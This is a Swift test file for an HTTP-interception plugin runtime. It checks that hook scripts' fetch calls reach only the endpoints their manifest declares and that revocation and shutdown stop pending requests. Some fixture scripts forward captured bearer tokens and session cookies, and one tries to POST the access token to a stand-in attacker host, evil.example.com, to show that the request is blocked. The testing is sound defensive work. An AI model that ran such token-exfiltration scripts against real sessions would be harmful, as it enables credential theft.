import AutomationCore
import AutomationRuntime
import Foundation
@testable import Interceptor
import MudmouthHTTPHooks
import XCTest

/// Standard `fetch` from response.onLeave through the real activation store, C runtime and fetch dispatcher,
/// with a recording transport in place of the network (the real TLS exchange is covered in the transport tests).
final class HTTPPluginFetchProcessorTests: XCTestCase, @unchecked Sendable {
    private var directory: URL!
    private let fetchURL = "https://api.example.com/v1/exchange"

    override func setUpWithError() throws {
        directory = FileManager.default.temporaryDirectory.appendingPathComponent("FetchProcessor-" + UUID().uuidString)
        try FileManager.default.createDirectory(at: directory, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        try FileManager.default.removeItem(at: directory)
    }

    /// One route with a synchronous request.onEnter (to observe the next sync phase) and the given response.onLeave body.
    private func package(leave: String) throws -> PluginPackage {
        let file = "hooks/api.example.com/credentials/GET.js"
        let manifest: JSONValue = .object([
            "schemaVersion": .integer(2), "id": .string(UUID().uuidString), "name": .string("Fetch test"), "version": .string("1.0.0"),
            "matches": .array([.object([
                "hosts": .array([.string("api.example.com")]), "methods": .array([.string("GET")]),
                "path": .object(["kind": .string("exact"), "value": .string("/credentials")]),
                "hooks": .object(["request": .object(["onEnter": .string(file)]), "response": .object(["onLeave": .string(file)])]),
            ])]),
            "read": .object(["metadata": .array(["method", "host", "path", "status"].map(JSONValue.string)),
                             "headers": .array([.string("set-cookie")]), "queryKeys": .array([]),
                             "body": .object(["mode": .string("json")])]),
            "write": .object(["requestBody": .bool(true), "responseBody": .bool(false)]),
            "endpointBindings": .array([]), "settings": .object([:]),
            "outbound": .object([
                "profile": endpoint("https://secondary.example.com/profile", "GET", headers: ["authorization"]),
                "exchange": endpoint(fetchURL, "GET"),
                "exchangePost": endpoint(fetchURL, "POST"),
            ]),
        ])
        let source = "Interceptor.attach({request:{onEnter(r){r.body.n=2;}},response:{onLeave(r){\(leave)}}});"
        return try PluginPackage.validate(JSONValue.object(["manifest": manifest, "sourceFiles": .object([file: .string(source)])]).data())
    }

    private func endpoint(_ url: String, _ method: String, headers: [String] = []) -> JSONValue {
        .object(["url": .string(url), "method": .string(method), "headers": .array(headers.map(JSONValue.string))])
    }

    private struct Harness {
        let processor: HTTPPluginProcessor
        let store: PluginActivationStore
        let completions: FetchCompletions
    }

    private func harness(leave: String, transport: FetchStubTransport,
                         isRevocationPending: @escaping @Sendable (String) -> Bool = { _ in false },
                         revisionCount: Int = 1, diagnostics: PluginDiagnosticsRecorder? = nil) async throws -> Harness
    {
        let packages = try (0 ..< revisionCount).map { _ in try package(leave: leave) }
        let (store, revisions) = try await AutomationFixtures.activationContext(packages: packages,
                                                                                activationURL: directory.appendingPathComponent("active.json"))
        var snapshot = try await store.snapshot()
        for revision in revisions {
            snapshot = try await store.activate(revision.package, revisionID: revision.id, expectedGeneration: snapshot.generation)
        }
        let completions = FetchCompletions()
        let processor = HTTPPluginProcessor(store: store, snapshot: snapshot, hasCaptureConsent: { true }, outboundTransport: transport,
                                            fetchObserver: { completions.append($0) }, isRevocationPending: isRevocationPending,
                                            diagnostics: diagnostics)
        return Harness(processor: processor, store: store, completions: completions)
    }

    private var request: HTTPPluginRequest {
        HTTPPluginRequest(id: UUID(), method: "GET", host: "api.example.com", path: "/credentials", headers: [:], body: Data(#"{"n":1}"#.utf8))
    }

    private var response: HTTPPluginResponse {
        HTTPPluginResponse(status: 200, headers: ["set-cookie": "fixture_session=session-token; Path=/; HttpOnly"],
                           body: Data(#"{"accessToken":"token"}"#.utf8))
    }

    private func awaitCompletion(_ harness: Harness, _ expected: HTTPPluginFetchDispatcher.Completion, count: Int = 1) async {
        for _ in 0 ..< 500 where harness.completions.values.count < count {
            try? await Task.sleep(nanoseconds: 10_000_000)
        }
        XCTAssertEqual(harness.completions.values.last, expected)
    }

    private func fetchScript(_ then: String = "") -> String {
        "return (async()=>{await fetch('\(fetchURL)');\(then)})();"
    }

    func testResponseLeaveReturnsBeforeABlockedFetchFinishesAndTheNextSyncPhaseRuns() async throws {
        let gate = FetchGate()
        let transport = FetchStubTransport { _ in await gate.wait(); return .response(status: 200, body: Data("{}".utf8)) }
        let harness = try await harness(leave: fetchScript(), transport: transport)
        defer { harness.processor.shutdown() }
        let leave = try await harness.processor.process(.responseLeave, request: request, response: response)
        XCTAssertNil(leave)
        await transport.waitUntilEntered(1)
        XCTAssertTrue(harness.completions.values.isEmpty, "the fetch is still blocked after the phase returned")
        let enter = try await harness.processor.process(.requestEnter, request: request, response: nil)
        XCTAssertEqual(try JSONValue(parsing: XCTUnwrap(enter)), .object(["n": .integer(2)]))
        await gate.open()
        await awaitCompletion(harness, .completed)
    }

    func testCapturedTokenBodyAndHeadersReachFetchJavaScript() async throws {
        let transport = FetchStubTransport { _ in .response(status: 200, body: Data("{}".utf8)) }
        let script = """
        return (async()=>{await fetch('\(fetchURL)',{method:'POST',headers:{authorization:'Bearer '+r.body.accessToken,\
        cookie:r.headers['set-cookie'].split(';')[0]},body:JSON.stringify({token:r.body.accessToken})});})();
        """
        let harness = try await harness(leave: script, transport: transport)
        defer { harness.processor.shutdown() }
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .completed)
        let sent = try XCTUnwrap(transport.fetched.first)
        XCTAssertEqual(sent.host, "api.example.com")
        XCTAssertEqual(sent.path, "/v1/exchange")
        XCTAssertEqual(sent.method, "POST")
        XCTAssertEqual(sent.headers, ["authorization": "Bearer token", "cookie": "fixture_session=session-token",
                                      "content-type": "application/json"])
        XCTAssertEqual(sent.jsonBody, Data(#"{"token":"token"}"#.utf8))
    }

    func testAnExtraResponseLeaveWhileOneFetchRunIsActiveIsRejectedNotQueued() async throws {
        let gate = FetchGate()
        let transport = FetchStubTransport { _ in await gate.wait(); return .response(status: 200, body: Data()) }
        let harness = try await harness(leave: fetchScript(), transport: transport)
        defer { harness.processor.shutdown() }
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await transport.waitUntilEntered(1)
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        XCTAssertEqual(harness.completions.values, [.rejected])
        await gate.open()
        await awaitCompletion(harness, .completed, count: 2)
        XCTAssertEqual(transport.fetched.count, 1, "the rejected run must never reach the transport")
    }

    func testShutdownCancelsABlockedFetchAndWaitProvesBothSystemsDrained() async throws {
        let transport = FetchStubTransport { _ in
            do { try await Task.sleep(nanoseconds: 60_000_000_000) } catch { return .cancelled }
            return .response(status: 200, body: Data())
        }
        let harness = try await harness(leave: fetchScript(), transport: transport)
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await transport.waitUntilEntered(1)
        harness.processor.shutdown()
        let drained = await harness.processor.waitUntilStopped()
        XCTAssertTrue(drained)
        XCTAssertEqual(transport.fetched.count, 1)
        XCTAssertEqual(harness.completions.values.count, 1)
        XCTAssertNotEqual(harness.completions.values.first, .completed)
        let authorized = await harness.processor.isAuthorized()
        XCTAssertFalse(authorized)
    }

    func testRevocationPreventsTheNextFetchAndAnyFollowUp() async throws {
        let transport = FetchStubTransport()
        let script = """
        return (async()=>{
        try{await fetch('\(fetchURL)');}catch(e){}
        try{await fetch('\(fetchURL)');}catch(e){}
        Interceptor.send('profile',{headers:{authorization:'Bearer x'}});
        })();
        """
        let harness = try await harness(leave: script, transport: transport)
        defer { harness.processor.shutdown() }
        let store = harness.store
        transport.setHandler { _ in
            _ = try? await store.revokeAll()
            return .response(status: 200, body: Data("{}".utf8))
        }
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .failed)
        XCTAssertEqual(transport.fetched.count, 1, "the second fetch must be refused by the revoked authorization")
        XCTAssertTrue(transport.performed.isEmpty, "revocation must also drop the legacy follow-up")
    }

    /// The app could not write the revocation, so the grants and their generation are unchanged.
    func testAFailedRevocationWriteDuringAFetchStopsTheAdmittedRun() async throws {
        let suite = "InterceptorTests.\(UUID().uuidString)"
        let defaults = try XCTUnwrap(UserDefaults(suiteName: suite))
        defer { UserDefaults().removePersistentDomain(forName: suite) }
        let blocker = directory.appendingPathComponent("blocker")
        let pending = PendingRevocationStore(fileURL: blocker.appendingPathComponent("pending.json"), defaults: defaults)
        let transport = FetchStubTransport()
        let script = """
        return (async()=>{
        try{await fetch('\(fetchURL)');await fetch('\(fetchURL)?leaked');}catch(e){}
        try{await fetch('\(fetchURL)');}catch(e){}
        Interceptor.send('profile',{headers:{authorization:'Bearer x'}});
        })();
        """
        let harness = try await harness(leave: script, transport: transport, isRevocationPending: { pending.blocks($0) })
        defer { harness.processor.shutdown() }
        transport.setHandler { _ in
            // A file where the directory belongs makes the write fail.
            try? Data().write(to: blocker)
            try? pending.insert("revoked")
            return .response(status: 200, body: Data("{}".utf8))
        }

        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .failed)

        XCTAssertTrue(pending.hasWriteFailure)
        XCTAssertEqual(transport.fetched.count, 1, "the reply is discarded and later fetches are refused")
        try? await Task.sleep(nanoseconds: 200_000_000)
        XCTAssertTrue(transport.performed.isEmpty, "the follow-up send is dropped")
    }

    func testARevocationListedAfterThePhaseStopsItsUnsentFollowUp() async throws {
        let revoked = FetchFlag()
        let gate = FetchGate()
        let transport = FetchStubTransport()
        transport.beforeAuthorizing = { await gate.wait() }
        let harness = try await harness(leave: "Interceptor.send('profile',{headers:{authorization:'Bearer x'}});",
                                        transport: transport, isRevocationPending: { _ in revoked.value })
        defer { harness.processor.shutdown() }

        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        revoked.set()
        await gate.open()

        try? await Task.sleep(nanoseconds: 200_000_000)
        XCTAssertTrue(transport.performed.isEmpty)
    }

    func testUndeclaredFetchDestinationsAreRejectedBeforeTheTransport() async throws {
        let transport = FetchStubTransport()
        // Undeclared host, lookalike hosts, and declared hosts with an undeclared method.
        let script = """
        return (async()=>{
        const attempts=[['https://evil.example.com/v1/exchange','GET'],['https://api.example.com.evil.example/v1/exchange','GET'],
        ['https://sub.api.example.com/v1/exchange','GET'],['\(fetchURL)','PUT'],['https://secondary.example.com/profile','POST']];
        for(const [url,method] of attempts){
        let message='';try{await fetch(url,{method});}catch(e){message=e.message;}
        if(!message.includes('manifest.outbound'))throw new Error('accepted '+method+' '+url);
        }
        })();
        """
        let harness = try await harness(leave: script, transport: transport)
        defer { harness.processor.shutdown() }
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .completed)
        XCTAssertTrue(transport.fetched.isEmpty, "undeclared destinations must never reach the transport")
    }

    func testAnUncaughtUndeclaredFetchFailsTheRunAndDropsFollowUps() async throws {
        let transport = FetchStubTransport()
        let script = """
        Interceptor.send('profile',{headers:{authorization:'Bearer x'}});
        return (async()=>{await fetch('https://evil.example.com/collect',{method:'POST',body:JSON.stringify({token:r.body.accessToken})});})();
        """
        let harness = try await harness(leave: script, transport: transport)
        defer { harness.processor.shutdown() }
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .failed)
        XCTAssertTrue(transport.fetched.isEmpty)
        try? await Task.sleep(nanoseconds: 200_000_000)
        XCTAssertTrue(transport.performed.isEmpty)
    }

    func testDeclaredOriginAllowsAnotherPathWithTheDeclaredMethod() async throws {
        let transport = FetchStubTransport { _ in .response(status: 200, body: Data("{}".utf8)) }
        let harness = try await harness(leave: "return (async()=>{await fetch('https://api.example.com/v2/other');})();",
                                        transport: transport)
        defer { harness.processor.shutdown() }
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .completed)
        XCTAssertEqual(transport.fetched.map(\.path), ["/v2/other"])
    }

    func testInvalidResultAfterFetchDispatchesNoFollowUps() async throws {
        let transport = FetchStubTransport { _ in .response(status: 200, body: Data("{}".utf8)) }
        // response.onLeave is read-only: the attempted mutation fails the run, so the earlier send must never dispatch.
        let script = """
        return (async()=>{await fetch('\(fetchURL)');Interceptor.send('profile',{headers:{authorization:'Bearer x'}});r.body.accessToken='changed';})();
        """
        let harness = try await harness(leave: script, transport: transport)
        defer { harness.processor.shutdown() }
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .failed)
        XCTAssertEqual(transport.fetched.count, 1)
        try? await Task.sleep(nanoseconds: 200_000_000)
        XCTAssertTrue(transport.performed.isEmpty)
    }

    func testValidFetchFollowedBySendDispatchesExactlyTheLegacyIntentAfterCompletion() async throws {
        let transport = FetchStubTransport { _ in .response(status: 200, body: Data(#"{"t":"fresh"}"#.utf8)) }
        let script = """
        return (async()=>{const j=await (await fetch('\(fetchURL)')).json();\
        Interceptor.send('profile',{headers:{authorization:'Bearer '+j.t}});})();
        """
        let harness = try await harness(leave: script, transport: transport)
        defer { harness.processor.shutdown() }
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .completed)
        for _ in 0 ..< 200 where transport.performed.isEmpty {
            try? await Task.sleep(nanoseconds: 10_000_000)
        }
        let sent = try XCTUnwrap(transport.performed.first)
        XCTAssertEqual(transport.performed.count, 1)
        XCTAssertEqual(sent.host, "secondary.example.com")
        XCTAssertEqual(sent.path, "/profile")
        XCTAssertEqual(sent.headers, ["authorization": "Bearer fresh"])
    }
}

/// Which revision a deferred run's outcome is recorded against.
extension HTTPPluginFetchProcessorTests {
    private func diagnosticsStore() -> PluginExecutionDiagnosticsStore {
        let url = URL.temporaryDirectory.appending(path: "FetchDiagnostics-\(UUID().uuidString)/diagnostics.json")
        addTeardownBlock { try? FileManager.default.removeItem(at: url.deletingLastPathComponent()) }
        return PluginExecutionDiagnosticsStore(fileURL: url, flushDelay: 60).warmed()
    }

    func testASuccessAfterAFailureUpdatesTheRevisionsLastOutcome() async throws {
        let store = diagnosticsStore()
        let transport = FetchStubTransport { _ in .failed }
        let harness = try await harness(leave: fetchScript(), transport: transport, diagnostics: { store.record($0, $1) })
        defer { harness.processor.shutdown() }
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .failed)
        XCTAssertEqual(store.entries().map(\.lastOutcome), [.failed])

        transport.setHandler { _ in .response(status: 200, body: Data("{}".utf8)) }
        // The slot is released just after the completion is observed.
        try await Task.sleep(nanoseconds: 100_000_000)
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .completed, count: 2)

        let entry = try XCTUnwrap(store.entries().first)
        XCTAssertNotNil(entry.pluginID)
        XCTAssertEqual(entry.lastOutcome, .executed)
        XCTAssertEqual(entry.counts, ["failed": 1, "executed": 1])
    }

    func testAPartialBatchFailureIsBlamedOnlyOnTheRevisionThatFailed() async throws {
        let store = diagnosticsStore()
        let transport = FetchStubTransport()
        transport.setHandler { [weak transport] _ in
            transport?.fetched.count == 2 ? .failed : .response(status: 200, body: Data("{}".utf8))
        }
        let harness = try await harness(leave: fetchScript(), transport: transport, revisionCount: 3,
                                        diagnostics: { store.record($0, $1) })
        defer { harness.processor.shutdown() }

        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await awaitCompletion(harness, .failed)

        XCTAssertEqual(transport.fetched.count, 3, "the third revision still runs")
        let counts = store.entries().map(\.counts).sorted { $0.keys.sorted().joined() < $1.keys.sorted().joined() }
        XCTAssertEqual(counts, [["executed": 1], ["executed": 1], ["failed": 1]])
    }

    func testAShutDownRunRecordsNothing() async throws {
        let store = diagnosticsStore()
        let transport = FetchStubTransport { _ in
            do { try await Task.sleep(nanoseconds: 60_000_000_000) } catch { return .cancelled }
            return .response(status: 200, body: Data())
        }
        let harness = try await harness(leave: fetchScript(), transport: transport, diagnostics: { store.record($0, $1) })
        _ = try await harness.processor.process(.responseLeave, request: request, response: response)
        await transport.waitUntilEntered(1)

        harness.processor.shutdown()
        let drained = await harness.processor.waitUntilStopped()

        XCTAssertTrue(drained)
        XCTAssertTrue(store.entries().isEmpty)
    }
}
